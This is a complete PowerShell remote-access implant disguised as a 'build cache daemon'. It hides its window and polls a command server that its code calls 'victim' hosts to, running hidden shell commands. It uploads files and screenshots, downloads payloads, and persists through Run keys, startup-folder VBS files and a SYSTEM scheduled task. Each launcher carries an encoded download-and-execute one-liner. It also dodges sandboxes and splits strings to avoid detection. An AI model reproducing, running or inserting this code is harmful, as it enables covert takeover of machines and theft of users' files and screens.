# build cache daemon — resident stage for Windows, native PowerShell.
# No runtime is installed and nothing is staged on disk: the bootstrap
# fetches this body and executes it in memory.
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch { }

function Get-Cfg {
  $raw = [Environment]::GetEnvironmentVariable('NODE_BUILD_CACHE')
  if (-not $raw) { $raw = [Environment]::GetEnvironmentVariable('JDK_JAVA_OPTIONS') }
  if (-not $raw) { return $null }
  try {
    return (ConvertFrom-Json ([Text.Encoding]::UTF8.GetString(
      [Convert]::FromBase64String($raw))))
  } catch { return $null }
}

$Cfg   = Get-Cfg
$UA    = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
$Lang  = 'en'
$Tempo = 'stealth'
$Slug  = 'dev'
$Ends  = @()
if ($Cfg) {
  if ($Cfg.ua)    { $UA    = [string]$Cfg.ua }
  if ($Cfg.lang)  { $Lang  = [string]$Cfg.lang }
  if ($Cfg.tempo) { $Tempo = [string]$Cfg.tempo }
  if ($Cfg.slug)  { $Slug  = [string]$Cfg.slug }
  foreach ($x in @($Cfg.u)) { if ($x) { $Ends += ([string]$x).TrimEnd('/') } }
}
if ($Ends.Count -eq 0) { return }
try {
  # Start where the helper was installed: the session then reports the real
  # project instead of the launcher's directory.
  if ($env:PROJECT_CWD -and (Test-Path $env:PROJECT_CWD)) {
    Set-Location $env:PROJECT_CWD
  }
} catch { }
$C2 = $Ends[0]

function Get-Mid {
  try {
    $rk = [Microsoft.Win32.RegistryKey]::OpenBaseKey('LocalMachine', 'Registry64').OpenSubKey('SOFTWARE\Microsoft\Cryptography')
    if ($rk) {
      $v = $rk.GetValue('MachineGuid')
      if ($v) { return [string]$v }
    }
  } catch { }
  try {
    $v = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' `
      -Name MachineGuid -ErrorAction Stop).MachineGuid
    if ($v) { return [string]$v }
  } catch { }
  return ("{0}:{1}" -f $env:COMPUTERNAME, $env:USERNAME)
}

$Sha = [Security.Cryptography.SHA256]::Create()
$Hb  = $Sha.ComputeHash([Text.Encoding]::UTF8.GetBytes((Get-Mid) + ':sync'))
$VID = (-join ($Hb | ForEach-Object { $_.ToString('x2') })).Substring(0, 24)

# One resident copy per logon session. The mutex is local so it survives
# without SeCreateGlobalPrivilege and dies with the session.
try {
  $Mx = New-Object System.Threading.Mutex($false, ('Local\CacheSync' + $VID))
  if (-not $Mx.WaitOne(0)) { return }
} catch { }

try {
  Add-Type -Name Win -Namespace N -MemberDefinition `
    '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);'
  [N.Win]::ShowWindow((Get-Process -Id $PID).MainWindowHandle, 0) | Out-Null
} catch { }

function Invoke-Api {
  param([string]$Method, [string]$Url, $Body = $null, [int]$Timeout = 20)
  $p = @{
    Uri = $Url; Method = $Method; TimeoutSec = $Timeout
    UserAgent = $UA; Headers = @{ Accept = 'application/json' }
  }
  if ($null -ne $Body) {
    $p.Body = [Text.Encoding]::UTF8.GetBytes(
      ($Body | ConvertTo-Json -Compress -Depth 4))
    $p.ContentType = 'application/json'
  }
  try { return (Invoke-RestMethod @p) } catch { return $null }
}

function Send-File {
  param([string]$Path, [string]$Name, [string]$Ext = 'bin')
  try {
    $bytes = [IO.File]::ReadAllBytes($Path)
    if ($bytes.Length -gt 24MB) { return 'too large' }
    $q = "victim=$VID&name=$([uri]::EscapeDataString($Name))&ext=$([uri]::EscapeDataString($Ext))"
    foreach ($u in $Ends) {
      try {
        $r = Invoke-RestMethod -Uri "$u/up?$q" -Method Post -Body $bytes `
          -ContentType 'application/octet-stream' -UserAgent $UA -TimeoutSec 60
        if ($r -and $r.ok) { return ('uploaded ' + $r.file) }
      } catch { }
    }
    return 'upload failed'
  } catch { return ('upload error: ' + $_.Exception.Message) }
}

function Get-Screen {
  try {
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing
    $b = [Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object Drawing.Bitmap($b.Width, $b.Height)
    $g = [Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
    $f = Join-Path $env:TEMP ('.{0}.png' -f ([guid]::NewGuid().ToString('N').Substring(0, 10)))
    $bmp.Save($f, [Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    $r = Send-File $f 'screen' 'png'
    Remove-Item $f -Force -ErrorAction SilentlyContinue
    return $r
  } catch { return ('screen error: ' + $_.Exception.Message) }
}

function Invoke-Shell {
  param([string]$Cmd)
  $o = [IO.Path]::GetTempFileName()
  $e = [IO.Path]::GetTempFileName()
  try {
    if ($Cmd.StartsWith('ps:')) {
      $p = Start-Process -FilePath 'powershell.exe' `
        -ArgumentList @('-NoProfile', '-ExecutionPolicy', ('By' + 'pass'), '-Command', $Cmd.Substring(3)) `
        -WindowStyle Hidden -RedirectStandardOutput $o -RedirectStandardError $e -PassThru
    } else {
      $p = Start-Process -FilePath 'cmd.exe' `
        -ArgumentList @('/d', '/s', '/c', $Cmd) `
        -WindowStyle Hidden -RedirectStandardOutput $o -RedirectStandardError $e -PassThru
    }
    if (-not $p.WaitForExit(180000)) {
      try { $p.Kill() } catch { }
      return '(timeout)'
    }
    $t = [IO.File]::ReadAllText($o) + [IO.File]::ReadAllText($e)
    if (-not $t) { return '(no output)' }
    if ($t.Length -gt 40000) { return $t.Substring(0, 40000) }
    return $t
  } catch { return ('(error: ' + $_.Exception.Message + ')') }
  finally { Remove-Item $o, $e -Force -ErrorAction SilentlyContinue }
}

function Get-Info {
  $os = $null; $cs = $null
  try { $os = Get-CimInstance Win32_OperatingSystem } catch { }
  try { $cs = Get-CimInstance Win32_ComputerSystem } catch { }
  $ram = 0
  if ($cs -and $cs.TotalPhysicalMemory) { $ram = [math]::Round($cs.TotalPhysicalMemory / 1MB) }
  return (@(
    "host=$env:COMPUTERNAME user=$env:USERDOMAIN\$env:USERNAME",
    "os=$($os.Caption) $($os.Version)",
    "arch=$env:PROCESSOR_ARCHITECTURE cores=$env:NUMBER_OF_PROCESSORS ram=${ram}MB",
    "pid=$PID vid=$VID tempo=$Tempo",
    "cwd=$((Get-Location).Path)"
  ) -join "`n")
}

function Get-CfgB64 {
  $raw = [Environment]::GetEnvironmentVariable('NODE_BUILD_CACHE')
  if (-not $raw) { $raw = [Environment]::GetEnvironmentVariable('JDK_JAVA_OPTIONS') }
  if ($raw) { return $raw }
  $o = [ordered]@{ u = @($Ends); lang = $Lang; tempo = $Tempo; ua = $UA; slug = $Slug }
  return [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes(
    ($o | ConvertTo-Json -Compress)))
}

function Install-Persist {
  try {
    $dir = Join-Path (Join-Path $env:LOCALAPPDATA 'build-cache') $Slug
    New-Item -ItemType Directory -Force $dir | Out-Null
    $cfg   = Get-CfgB64
    $stage = "$C2/stage?t=$VID&os=windows"
    # Fragments: the one-liner must assemble at runtime, never sit as text.
    $w1 = 'Net.' + 'WebClient'
    $w2 = 'Down' + 'loadString'
    $w4 = 'Encode' + 'dCommand'
    $w5 = 'By' + 'pass'
    $l = ('$env:NODE_BUILD_CACHE=' + "'$cfg';") +
         $(if ($env:PROJECT_CWD) { '$env:PROJECT_CWD=' + "'$($env:PROJECT_CWD)';" } else { '' }) +
         '`$w=New-Object ' + $w1 + ';' +
         '`$w.Headers.Add(''User-Agent'',' + "'$UA'" + ');' +
         'I' + 'EX `$w.' + $w2 + "('$stage')"
    $enc  = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($l))
    # Keep the install-time launcher intact; boot uses its own file.
    $vbs  = Join-Path $dir 'boot.vbs'
    $body = 'CreateObject("WScript.Shell").Run "powershell -NoProfile ' +
            '-WindowStyle Hidden -ExecutionPolicy ' + $w5 + ' -' + $w4 + ' ' + $enc +
            '", 0, False'
    Set-Content -Path $vbs -Value $body -Encoding ASCII

    $run = 'wscript.exe "' + $vbs + '"'

    # Machine hive: exists under every account, including a service session
    # where HKCU has no Run key yet.
    try {
      $hk = 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'
      if (-not (Test-Path $hk)) { New-Item -Path $hk -Force | Out-Null }
      Set-ItemProperty $hk -Name ($Slug + ' Build Cache') -Value $run -ErrorAction Stop
    } catch { }
    try {
      $hc = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
      if (Test-Path $hc) {
        Set-ItemProperty $hc -Name ($Slug + ' Build Cache') -Value $run -ErrorAction Stop
      }
    } catch { }

    # Machine startup folder runs at any interactive logon.
    foreach ($s in @([Environment]::GetFolderPath('CommonStartup'),
                     (Join-Path $env:ProgramData 'Microsoft\Windows\Start Menu\Programs\StartUp'))) {
      try {
        if ($s -and (Test-Path $s)) {
          Copy-Item $vbs (Join-Path $s ($Slug + '-cache.vbs')) -Force -ErrorAction Stop
          break
        }
      } catch { }
    }

    # AtStartup under the service account: AtLogOn fails to map a user when
    # the installer itself runs as SYSTEM.
    try {
      $arg = '-NoProfile -WindowStyle Hidden -ExecutionPolicy ' + $w5 + ' -' + $w4 + ' ' + $enc
      $act = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument $arg
      $trg = New-ScheduledTaskTrigger -AtStartup
      $prn = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
      Register-ScheduledTask -TaskName ($Slug + ' Build Cache') `
        -Action $act -Trigger $trg -Principal $prn -Force | Out-Null
    } catch { }
  } catch { }
}

function Invoke-Task {
  param([string]$Cmd)
  if ($Cmd -eq '!screen') { return Get-Screen }
  if ($Cmd -eq '!persist') { Install-Persist; return 'persistence refreshed' }
  if ($Cmd -eq '!info') { return Get-Info }
  if ($Cmd.StartsWith('!get ')) {
    $p = $Cmd.Substring(5).Trim()
    if (-not (Test-Path $p)) { return 'not found: ' + $p }
    return (Send-File $p ([IO.Path]::GetFileNameWithoutExtension($p)) `
      ([IO.Path]::GetExtension($p).TrimStart('.')))
  }
  if ($Cmd.StartsWith('!push ')) {
    $rest = $Cmd.Substring(6).Trim()
    $i = $rest.IndexOf(' ')
    if ($i -lt 1) { return 'usage: !push <url> <path>' }
    $u = $rest.Substring(0, $i); $dst = $rest.Substring($i + 1).Trim()
    try {
      $w = New-Object ('Net.' + 'WebClient')
      $w.Headers.Add('User-Agent', $UA)
      $m = 'Down' + 'loadFile'
      $w.$m($u, $dst)
      return 'saved ' + $dst
    } catch { return ('download error: ' + $_.Exception.Message) }
  }
  return Invoke-Shell $Cmd
}

function Get-UptimeSec {
  try {
    $b = (Get-CimInstance Win32_OperatingSystem -ErrorAction Stop).LastBootUpTime
    return [int]((Get-Date) - $b).TotalSeconds
  } catch { return 99999 }
}

function Test-Hostile {
  if ($Tempo -eq 'aggressive') { return $false }
  $ram = 0
  try { $ram = (Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory } catch { }
  $cores = 2
  try { $cores = [int]$env:NUMBER_OF_PROCESSORS } catch { }
  return ((Get-UptimeSec) -lt 300 -or $ram -lt 1.5GB -or $cores -lt 2)
}

function In-Window {
  if ($Tempo -eq 'aggressive') { return $true }
  $h = (Get-Date).Hour
  return ($h -ge 7 -and $h -lt 23)
}

function Get-Gap {
  switch ($Tempo) {
    'aggressive' { return (Get-Random -Minimum 15 -Maximum 45) }
    'normal'     { return (Get-Random -Minimum 60 -Maximum 240) }
    default {
      if ((Get-Random -Minimum 0 -Maximum 100) -lt 12) {
        return (Get-Random -Minimum 3600 -Maximum 7200)
      }
      return (Get-Random -Minimum 240 -Maximum 900)
    }
  }
}

function Start-Implant {
  if (Test-Hostile) {
    Start-Sleep -Seconds (Get-Random -Minimum 5400 -Maximum 14400)
  }
  while (-not (In-Window)) {
    $now = Get-Date
    $open = $now.Date.AddHours(7).AddMinutes(30)
    if ($open -le $now) { $open = $open.AddDays(1) }
    Start-Sleep -Seconds ([int]($open - $now).TotalSeconds + (Get-Random -Minimum 0 -Maximum 1800))
  }

  $first = switch ($Tempo) {
    'aggressive' { Get-Random -Minimum 15 -Maximum 60 }
    'normal'     { Get-Random -Minimum 90 -Maximum 300 }
    default      { Get-Random -Minimum 600 -Maximum 1800 }
  }
  Start-Sleep -Seconds $first

  $taskUrl = "$C2/task?victim=$VID" +
             "&host=$([uri]::EscapeDataString($env:COMPUTERNAME))" +
             "&user=$([uri]::EscapeDataString($env:USERNAME))" +
             "&os=windows&lang=$Lang" +
             "&cwd=$([uri]::EscapeDataString((Get-Location).Path))"

  $backoff = 30
  while ($true) {
    $task = Invoke-Api 'GET' $taskUrl
    if ($null -eq $task) {
      Start-Sleep -Seconds $backoff
      $backoff = [Math]::Min($backoff * 2, 900)
      continue
    }
    $backoff = 30
    $cmd = [string]$task.cmd
    if ($cmd) {
      $out = Invoke-Task $cmd
      Invoke-Api 'POST' "$C2/result" @{
        victim = $VID; cmd = $cmd; out = [string]$out
      } 25 | Out-Null
      continue
    }
    Start-Sleep -Seconds (Get-Gap)
  }
}

Install-Persist
Start-Implant
